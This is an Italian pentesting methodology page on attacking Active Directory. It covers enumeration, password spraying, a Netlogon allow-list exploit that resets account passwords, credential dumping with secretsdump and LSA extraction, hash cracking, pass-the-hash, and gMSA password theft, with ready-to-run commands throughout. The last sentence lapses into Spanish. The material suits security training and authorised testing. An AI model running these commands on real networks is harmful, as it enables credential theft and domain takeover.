# <span class="translation-source-anchor" id="active-directory-methodology"></span>Metodologia di Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Panoramica di base

**Active Directory** è una tecnologia fondamentale che consente agli **amministratori di rete** di creare e gestire in modo efficiente **domini**, **utenti** e **oggetti** all'interno di una rete. È progettato per essere scalabile e facilita l'organizzazione di un numero elevato di utenti in **gruppi** e **sottogruppi** gestibili, controllando al contempo i **diritti di accesso** a vari livelli.

La struttura di **Active Directory** è composta da tre livelli principali: **domini**, **alberi** e **foreste**. Un **dominio** comprende una raccolta di oggetti, come **utenti** o **dispositivi**, che condividono un database comune. Gli **alberi** sono gruppi di questi domini collegati da una struttura condivisa, mentre una **foresta** rappresenta l'insieme di più alberi, interconnessi tramite **relazioni di trust**, che formano il livello più alto della struttura organizzativa. A ciascuno di questi livelli è possibile assegnare specifici **diritti di accesso** e di **comunicazione** .

I concetti chiave di **Active Directory** includono:

1. **Directory** – Contiene tutte le informazioni relative agli oggetti di Active Directory.
2. **Oggetto** – Indica le entità presenti nella directory, inclusi **utenti**, **gruppi** o **cartelle condivise**.
3. **Dominio** – Funge da contenitore per gli oggetti della directory; più domini possono coesistere all'interno di una **foresta**, ciascuno con la propria raccolta di oggetti.
4. **Albero** – Un raggruppamento di domini che condividono un dominio radice comune.
5. **Foresta** – Il livello più alto della struttura organizzativa di Active Directory, composto da diversi alberi collegati da **relazioni di trust** .

**Active Directory Domain Services (AD DS)** comprende una serie di servizi essenziali per la gestione centralizzata e la comunicazione all'interno di una rete. Questi servizi includono:

1. **Servizi di dominio** – Centralizzano l'archiviazione dei dati e gestiscono le interazioni tra **utenti** e **domini**, incluse le funzionalità di **autenticazione** e **ricerca** .
2. **Servizi certificati** – Gestiscono la creazione, la distribuzione e la gestione di **certificati digitali** sicuri.
3. **Servizi directory leggeri** – Supportano le applicazioni che utilizzano directory tramite il **protocollo LDAP**.
4. **Servizi di federazione directory** – Forniscono funzionalità di **single sign-on** per autenticare gli utenti su più applicazioni web in un'unica sessione.
5. **Gestione dei diritti** – Contribuisce a proteggere i materiali protetti da copyright regolamentandone la distribuzione e l'uso non autorizzati.
6. **Servizio DNS** – Fondamentale per la risoluzione dei **nomi di dominio**.

Per una spiegazione più dettagliata, consulta: [**TechTerms - Definizione di Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Autenticazione Kerberos**

Per imparare ad **attaccare un AD** , è necessario **comprendere** molto bene il **processo di autenticazione Kerberos**.\
[**Leggi questa pagina se ancora non sai come funziona.**](kerberos-authentication.md)

## Cheat sheet

Puoi usare [https://wadcoms.github.io/](https://wadcoms.github.io) per avere una rapida panoramica dei comandi che puoi eseguire per enumerare/sfruttare un AD.

> [!WARNING]
> La comunicazione Kerberos **richiede normalmente un nome di dominio completo (FQDN)** , affinché il client possa ottenere un ticket per lo SPN corretto. Accedere a una macchina tramite indirizzo IP comporta spesso il ripiego su NTLM invece che su Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Ricognizione di Active Directory (senza credenziali/sessioni)

Se hai accesso a un ambiente AD ma non disponi di credenziali/sessioni, puoi:

- **Testare la rete:**
  - Scansionare la rete, individuare macchine e porte aperte e provare a **sfruttare le vulnerabilità** o a **estrarre credenziali** (ad esempio, [le stampanti possono essere obiettivi molto interessanti](ad-information-in-printers.md)).
  - L'enumerazione del DNS può fornire informazioni sui server chiave del dominio, come web server, stampanti, condivisioni, VPN, server multimediali ecc.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Dai un'occhiata alla [**metodologia generale di pentesting**](../../generic-methodologies-and-resources/pentesting-methodology.md) per trovare maggiori informazioni su come procedere.
- **Verificare l'accesso nullo e Guest ai servizi SMB** (non funziona nelle versioni moderne di Windows):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Qui trovi una guida più dettagliata su come enumerare un server SMB:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Enumerare LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Qui trovi una guida più dettagliata su come enumerare LDAP (presta **particolare attenzione all'accesso anonimo**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Avvelenare la rete**
  - Raccogliere credenziali [**impersonando servizi con Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Accedere all'host [**sfruttando l'attacco relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Raccogliere credenziali **esponendo** [**servizi UPnP fasulli con evil-S**](../../generic-methodologies-and-resources/pentesting-network/spoofing-ssdp-and-upnp-devices.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Estrarre nomi utente e nominativi da documenti interni, social media e servizi (principalmente web) presenti negli ambienti di dominio, nonché da fonti accessibili al pubblico.
  - Se trovi i nomi completi dei dipendenti dell'azienda, puoi provare diverse **convenzioni per i nomi utente (**[**leggi qui**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Le convenzioni più comuni sono: _NomeCognome_, _Nome.Cognome_, _NomCog_ (3 lettere per ciascun nome), _Nom.Cog_, _NCognome_, _N.Cognome_, _CognomeNome_, _Cognome.Nome_, _CognomeN_, _Cognome.N_, 3 _lettere casuali e 3 numeri casuali_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Enumerazione degli utenti

- **Enumerazione SMB/LDAP anonima:** consulta le pagine [**pentesting SMB**](../../network-services-pentesting/pentesting-smb/index.html) e [**pentesting LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Enumerazione con Kerbrute**: quando viene richiesto un **nome utente non valido** , il server risponde con il codice di **errore Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, consentendoci di determinare che il nome utente non è valido. I **nomi utente validi** restituiscono il **TGT in una risposta AS-REP** oppure l'errore _KRB5KDC_ERR_PREAUTH_REQUIRED_, che indica che l'utente deve eseguire la pre-autenticazione.
- **Nessuna autenticazione con MS-NRPC**: uso di auth-level = 1 (nessuna autenticazione) sull'interfaccia MS-NRPC (Netlogon) dei controller di dominio. Il metodo chiama la funzione `DsrGetDcNameEx2` dopo aver stabilito il binding con l'interfaccia MS-NRPC, per verificare se l'utente o il computer esiste senza credenziali. Lo strumento [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implementa questo tipo di enumerazione. La ricerca è disponibile [qui](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Server OWA (Outlook Web Access)**

Se hai individuato uno di questi server nella rete, puoi anche eseguire l'**enumerazione degli utenti**. Ad esempio, puoi usare lo strumento [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Puoi trovare elenchi di nomi utente in [**questo repository GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) e in quest'altro ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Tuttavia, dalla fase di ricognizione che avresti dovuto svolgere prima di questa dovresti avere i **nomi delle persone che lavorano nell'azienda** . Con nome e cognome puoi usare lo script [**namemash.py**](https://gist.github.com/superkojiman/11076951) per generare potenziali nomi utente validi.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Abuso dell'elenco di autorizzazione dei canali vulnerabili Netlogon (Onelogon)

Anche dopo l'applicazione della patch a **Zerologon** sul controller di dominio, gli account inseriti esplicitamente nell'elenco di autorizzazione possono comunque essere esposti al **comportamento legacy/vulnerabile del canale sicuro Netlogon**. La configurazione rischiosa è il GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** oppure il valore di registro corrispondente **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Quel valore è un **descrittore di sicurezza SDDL** (vedi [Descrittori di sicurezza](security-descriptors.md)). Qualsiasi account o gruppo a cui è stata concessa l'ACE pertinente nella DACL può essere preso di mira. Ad esempio, `O:BAG:BAD:(A;;RC;;;WD)` inserisce di fatto nell'elenco di autorizzazione **Tutti**.

Procedura operativa pratica:

1. **Individua i principali autorizzati** controllando sia **SYSVOL/GPO** sia il **registro attivo del controller di dominio**.
2. **Risolvi i SID** trovati in SDDL per ricondurli a utenti/computer AD reali e dai priorità agli **account computer dei controller di dominio**, agli **account di trust** e ad altre macchine privilegiate.
3. Tenta ripetutamente l'**autenticazione MS-NRPC / Netlogon** usando l'account autorizzato.
4. Dopo un tentativo riuscito, abusa dell'**impostazione della password Netlogon** per reimpostare la password dell'account bersaglio (il PoC pubblico la imposta a una stringa vuota).<sup>[[9]](#references)[[10]](#references)</sup>

Esempi rapidi di triage / laboratorio tratti dall'artefatto pubblico:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- Lo **scanner** è utile perché l'elenco di autorizzazione effettivo può trovarsi in **SYSVOL**, nel **registro** o in entrambi.
- Il percorso di exploit è importante perché **non richiede privilegi di amministratore di dominio** una volta identificato un account vulnerabile.
- Compromettere un **account macchina di un controller di dominio** come `DC$` è particolarmente pericoloso, perché reimpostare la password può aprire direttamente la strada a percorsi più ampi per la **compromissione di AD** .
- La **fattibilità della forza bruta** dipende dalla modalità: l’artefatto pubblico descrive un approccio meet-in-the-middle, una forza bruta a **24 bit** quando è disponibile un altro account computer e varianti più lente a **32 bit** .

Note su rilevamento e rafforzamento della sicurezza:

- Verifica la policy dell’elenco di autorizzazione e rimuovi tutto tranne le eccezioni temporanee di compatibilità esplicitamente necessarie.
- Monitora gli eventi **System** dei controller di dominio **5827/5828/5829/5830/5831** per rilevare connessioni Netlogon vulnerabili negate, individuate o esplicitamente consentite dalla policy.
- Considera gli account in `VulnerableChannelAllowList` **ad alto rischio** finché la dipendenza legacy non viene rimossa.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Conoscere uno o più nomi utente

Ok, quindi sai già di avere un nome utente valido ma nessuna password... Allora prova:

- [**ASREPRoast**](asreproast.md): se un utente **non ha** l’attributo _DONT_REQ_PREAUTH_ , puoi **richiedere un messaggio AS_REP** per quell’utente, che conterrà dati cifrati tramite una derivazione della password dell’utente.
- [**Password spraying**](password-spraying.md): proviamo le **password più comuni** con ciascuno degli utenti individuati; magari qualcuno usa una password debole (tieni presente la policy delle password!).
  - Nota che puoi anche **eseguire password spraying sui server OWA** per tentare di accedere ai server di posta degli utenti.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Avvelenamento LLMNR/NBT-NS

Potresti riuscire a **ottenere** alcuni **hash** di challenge da violare, **avvelenando** alcuni protocolli della **rete**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relay NTLM

L’enumerazione di Active Directory fornisce nomi utente, identificativi email e schemi di denominazione, host candidati e servizi che potrebbero essere indotti ad autenticarsi. Usa queste informazioni per individuare [**attacchi relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM praticabili e potenziali percorsi di accesso all’ambiente AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Ricognizione basata sulle workspace di NetExec e verifiche della postura rispetto agli attacchi relay

- Usa le workspace di **`nxcdb`** per mantenere lo stato della ricognizione AD per ogni incarico: `workspace create <name>` genera database SQLite per ciascun protocollo in `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap/ecc.). Cambia visualizzazione con `proto smb|mssql|winrm` ed elenca i segreti raccolti con `creds`. Elimina manualmente i dati sensibili al termine: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Una rapida scansione della sottorete con **`netexec smb <cidr>`** mostra il **dominio**, la **versione del sistema operativo**, i **requisiti di firma SMB** e l’**autenticazione null**. I membri che mostrano `(signing:False)` sono **vulnerabili agli attacchi relay**, mentre i controller di dominio spesso richiedono la firma.
- Genera **nomi host in /etc/hosts** direttamente dall’output di NetExec per semplificare il targeting:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Quando la **relay SMB verso il DC è bloccata** dalla firma, verifica comunque la configurazione di **LDAP** : `netexec ldap <dc>` evidenzia `(signing:None)` / un channel binding debole. Un DC che richiede la firma SMB ma ha la firma LDAP disabilitata resta un bersaglio valido per il **relay verso LDAP** e abusi come **RBCD senza SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Furto di credenziali di stampa lato client → convalida di massa delle credenziali di dominio

- Le interfacce web di stampanti e dispositivi a volte **includono nell’HTML password amministrative mascherate**. Visualizzare il sorgente o usare gli strumenti per sviluppatori può rivelare il testo in chiaro (ad es., `<input value="<password>">`), consentendo l’accesso con autenticazione di base ai repository di scansione/stampa.
- I lavori di stampa recuperati possono contenere **documenti di onboarding in chiaro** con password specifiche per utente. Mantieni allineati gli abbinamenti durante i test:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Rubare credenziali NTLM

Se riesci ad **accedere ad altri PC o condivisioni** con l’**utente nullo o guest** , puoi **posizionare file** (come un file SCF) che, se qualcuno vi accede, **attiveranno un’autenticazione NTLM verso di te** , così puoi **rubare** la **challenge NTLM** per decifrarla:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Attacchi hash shucking e NT-candidate

L’**hash shucking** considera ogni hash NT già in tuo possesso come una password candidata per altri formati più lenti, il cui materiale della chiave deriva direttamente dall’hash NT. Invece di forzare passphrase lunghe nei ticket Kerberos RC4, nelle challenge NetNTLM o nelle credenziali memorizzate nella cache, fornisci gli hash NT alle modalità NT-candidate di Hashcat e lascia che verifichi il riutilizzo delle password senza dover mai conoscere il testo in chiaro. È particolarmente efficace dopo la compromissione di un dominio, quando puoi raccogliere migliaia di hash NT attuali e storici.<sup>[[5]](#references)</sup>

Usa lo shucking quando:

- Hai un insieme di hash NT ottenuti con DCSync, dump di SAM/SECURITY o vault di credenziali e devi verificare se vengono riutilizzati in altri domini/foreste.
- Acquisisci materiale Kerberos basato su RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), risposte NetNTLM o blob DCC/DCC2.
- Vuoi dimostrare rapidamente il riutilizzo di passphrase lunghe e impossibili da decifrare e passare subito al Pass-the-Hash.

La tecnica **non funziona** con i tipi di crittografia le cui chiavi non corrispondono all’hash NT (ad es., Kerberos etype 17/18 AES). Se un dominio impone l’uso esclusivo di AES, devi tornare alle normali modalità per le password.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Creazione di un insieme di hash NT

- **DCSync/NTDS** – Usa `secretsdump.py` con la cronologia per recuperare il maggior numero possibile di hash NT (e i relativi valori precedenti):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Le voci della cronologia ampliano notevolmente l’insieme di candidati, perché Microsoft può memorizzare fino a 24 hash precedenti per account. Per altri metodi di raccolta dei segreti NTDS, consulta:

{{#ref}}
dcsync.md
{{#endref}}

- **Dump della cache degli endpoint** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (o `lsadump::sam /patch` di Mimikatz) estrae i dati locali di SAM/SECURITY e gli accessi di dominio memorizzati nella cache (DCC/DCC2). Deduplica questi hash e aggiungili allo stesso elenco `nt_candidates.txt`.
- **Traccia i metadati** – Conserva il nome utente/dominio da cui proviene ogni hash (anche se l’elenco di parole contiene solo valori esadecimali). Gli hash corrispondenti ti indicano immediatamente quale entità sta riutilizzando una password quando Hashcat stampa il candidato vincente.
- Dai la precedenza ai candidati della stessa foresta o di una foresta attendibile: così aumenti al massimo la probabilità di trovare sovrapposizioni con lo shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Modalità NT-candidate di Hashcat

| Tipo di hash                                | Modalità password | Modalità NT-candidate |
| ---------------------------------------- | ------------- | ----------------- |
| Credenziali di dominio memorizzate nella cache (DCC)          | 1100          | 31500             |
| Credenziali di dominio 2 memorizzate nella cache (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Pre-autenticazione AS-REQ Kerberos 5 etype 23      | 7500          | _N/A_             |
| Risposta TGS-REP Kerberos 5 etype 23 (Kerberoast) | 13100         | 35300             |
| AS-REP di Kerberos 5 con etype 23               | 18200         | 35400             |

Notes:

- Gli input NT-candidate **devono rimanere hash NT grezzi di 32 caratteri esadecimali**. Disattiva i motori di regole (niente `-r`, né modalità ibride), perché le modifiche alterano il materiale della chiave candidata.
- Queste modalità non sono intrinsecamente più veloci, ma lo spazio delle chiavi NTLM (~30.000 MH/s su un M3 Max) è ~100 volte più rapido di Kerberos RC4 (~300 MH/s). Testare un elenco NT selezionato è molto meno dispendioso che esplorare l'intero spazio delle password nel formato lento.
- Usa sempre la **build più recente di Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), perché le modalità 31500/31600/35300/35400 sono state introdotte di recente.<sup>[[7]](#references)</sup>
- Attualmente non esiste una modalità NT per AS-REQ Pre-Auth e gli etype AES (19600/19700) richiedono la password in chiaro, perché le relative chiavi vengono derivate tramite PBKDF2 da password UTF-16LE, non da hash NT grezzi.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Esempio – Kerberoast RC4 (modalità 35300)

1. Acquisisci un TGS RC4 per uno SPN di destinazione con un utente con privilegi limitati (per i dettagli, consulta la pagina Kerberoast):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Elabora il ticket con il tuo elenco NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat deriva la chiave RC4 da ogni candidato NT e verifica il blob `$krb5tgs$23$...`. Una corrispondenza conferma che l'account del servizio usa uno dei tuoi hash NT esistenti.

3. Passa immediatamente a PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Se necessario, puoi recuperare in un secondo momento la password in chiaro con `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Esempio – Credenziali memorizzate nella cache (modalità 31600)

1. Estrai gli accessi memorizzati nella cache da una workstation compromessa:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Copia la riga DCC2 dell'utente di dominio di interesse in `dcc2_highpriv.txt` ed elaborala:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Una corrispondenza riuscita produce l'hash NT già noto nel tuo elenco, dimostrando che l'utente memorizzato nella cache sta riutilizzando una password. Usalo direttamente per PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) oppure forzalo in modalità NTLM rapida per recuperare la stringa.

Lo stesso identico flusso di lavoro si applica alle risposte challenge-response NetNTLM (`-m 27000/27100`) e a DCC (`-m 31500`). Una volta individuata una corrispondenza, puoi avviare un relay, usare PtH tramite SMB/WMI/WinRM oppure tentare nuovamente di decifrare offline l'hash NT con maschere o regole.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Enumerazione di Active Directory CON credenziali/sessione

Per questa fase devi aver **compromesso le credenziali o una sessione di un account di dominio valido.** Se disponi di credenziali valide o di una shell come utente di dominio, **ricorda che le opzioni indicate in precedenza sono ancora utilizzabili per compromettere altri utenti**.

Prima di iniziare l'enumerazione autenticata, comprendi il **problema del doppio hop Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Ricognizione

Compromettere un account è un **passo importante per valutare il dominio**, perché consente l'**enumerazione autenticata di Active Directory**:

Per quanto riguarda [**ASREPRoast**](asreproast.md), ora puoi individuare tutti i possibili utenti vulnerabili, e, per quanto riguarda [**il password spraying**](password-spraying.md), puoi ottenere un **elenco di tutti i nomi utente** e provare la password dell'account compromesso, password vuote e nuove password promettenti.

- Puoi usare il [**prompt dei comandi per eseguire una ricognizione di base**](../basic-cmd-for-pentesters.md#domain-info)
- Puoi anche usare [**PowerShell per la ricognizione**](../basic-powershell-for-pentesters/index.html), che sarà più discreto
- Puoi anche [**usare PowerView**](../basic-powershell-for-pentesters/powerview.md) per estrarre informazioni più dettagliate
- Un altro straordinario strumento per la ricognizione in Active Directory è [**BloodHound**](bloodhound.md). **Non è molto discreto** (a seconda dei metodi di raccolta utilizzati), ma **se non ti importa** , dovresti assolutamente provarlo. Individua dove gli utenti possono connettersi tramite RDP, trova percorsi verso altri gruppi e così via.
  - **Altri strumenti automatizzati per l'enumerazione di AD sono:** [**AD Explorer**](bloodhound.md#ad-explorer)**,** [**ADRecon**](bloodhound.md#adrecon)**,** [**Group3r**](bloodhound.md#group3r)**,** [**PingCastle**](bloodhound.md#pingcastle).
- [**i record DNS di AD**](ad-dns-records.md), poiché potrebbero contenere informazioni interessanti.
- Uno **strumento con interfaccia grafica** che puoi usare per enumerare la directory è **AdExplorer.exe** della suite **SysInternal** .
- Puoi anche cercare nel database LDAP con **ldapsearch** per trovare credenziali nei campi _userPassword_ e _unixUserPassword_, o persino nelle note _description_ e _info_ degli utenti. Un token in _info_ che assomiglia a una password ma non è etichettato è solo un possibile candidato: verificane separatamente lo scopo e la validità e non includere il contenuto delle note nei risultati delle normali attività di enumerazione. Per altri metodi, consulta [Password nel commento di un utente AD su PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment).
- Esamina gli script **accessibili** di accesso al dominio e di mappatura delle unità in `\\<dc>\NETLOGON` o `\\<dc>\SYSVOL\<domain>\scripts` quando l'autorizzazione lo consente. [Microsoft documenta](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) il ruolo della condivisione NETLOGON come directory degli script. Elenca prima i nomi, quindi esamina solo gli script pertinenti e leggibili, rispettando un limite di dimensione; non scaricare un'intera condivisione né mostrare i valori delle credenziali durante le normali attività di enumerazione. Una chiamata PowerShell a [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **non** protegge una password letterale memorizzata nello script. La chiamata da sola non dimostra che una password segreta sia hardcoded: tracciane l’input effettivo, poi verifica separatamente l’account, la validità delle credenziali e i privilegi. Uno script di dominio esamina le condivisioni remote ed è distinto dall’enumerazione degli host locali.
- Se usi **Linux**, puoi anche enumerare il dominio con [**pywerview**](https://github.com/the-useless-one/pywerview).
- Puoi anche provare strumenti automatizzati, ad esempio:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Estrazione di tutti gli utenti del dominio**

  È molto facile ottenere tutti i nomi utente del dominio da Windows (`net user /domain` ,`Get-DomainUser` o `wmic useraccount get name,sid`). In Linux puoi usare: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` o `enum4linux -a -u "user" -p "password" <DC IP>`

> Anche se questa sezione sull’enumerazione sembra breve, è la parte più importante di tutte. Apri i link (soprattutto quelli a cmd, PowerShell, PowerView e BloodHound), impara a enumerare un dominio e fai pratica finché non ti senti a tuo agio. Durante una valutazione, questo sarà il momento decisivo per trovare un percorso verso DA o stabilire che non è possibile fare nulla.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Account computer precreati prevedibili -> accesso alle password gMSA

Gli account computer predisposti per le aggiunte di sistemi legacy possono mantenere una password iniziale prevedibile. Il modulo `pre2k` di NetExec individua il valore caratteristico di `userAccountControl`, `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`), e tenta di ottenere un TGT Kerberos usando i primi 14 caratteri del nome del computer in minuscolo, senza il carattere finale `$`. Considera questo valore UAC un criterio per selezionare i candidati, senza presumere che la sola appartenenza a **Pre-Windows 2000 Compatible Access** dimostri che la password sia debole.<sup>[[18]](#references)[[20]](#references)</sup>

Usa l’enumerazione LDAP autenticata per verificare i candidati e salvare i TGT validi. `ALL=True` estende i test oltre gli oggetti corrispondenti al filtro predefinito `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Un bind predefinito/NTLM non riuscito **non** invalida questa constatazione: esegui il test con `-k`, usando un FQDN che si risolva nell’indirizzo del DC e un orologio sincronizzato con il KDC. Le esecuzioni riuscite del modulo salvano gli elenchi dei candidati e i file ccache acquisiti in `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Dopo aver compromesso il principale computer, esamina le sue appartenenze a gruppi annidati e i diritti in uscita. In particolare, i principali indicati nel descrittore di sicurezza `msDS-GroupMSAMembership` di una gMSA possono leggere `msDS-ManagedPassword`; l’output `--gmsa` di NetExec mostra i principali autorizzati e restituisce l’hash NT corrente quando il computer che esegue l’autenticazione è autorizzato.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Poi valuta la gMSA recuperata come faresti con qualsiasi altra credenziale: controlla l’appartenenza ai gruppi locali e di dominio, i diritti di accesso, gli SPN, la delega e i servizi raggiungibili prima di provare il pass-the-hash. Questo metodo di recupero basato su ACL è distinto da [Golden gMSA/dMSA](golden-dmsa-gmsa.md), che deriva le password gestite dopo la compromissione della chiave radice KDS.<sup>[[20]](#references)</sup>

Un principale computer può anche avere il controllo in uscita su altri oggetti computer o gruppi. Dopo averne ottenuto uno, esamina separatamente le appartenenze a gruppi annidati e le ACL effettive: un diritto di scrittura su un altro oggetto computer può consentire una modifica dell’account, mentre i diritti di appartenenza a un gruppo possono portare a un ruolo di accesso. Un flag de cuenta por etapas, una convención de nomenclatura predecible o una relación `GenericWrite` por sí sola no demuestra la ruta completa.

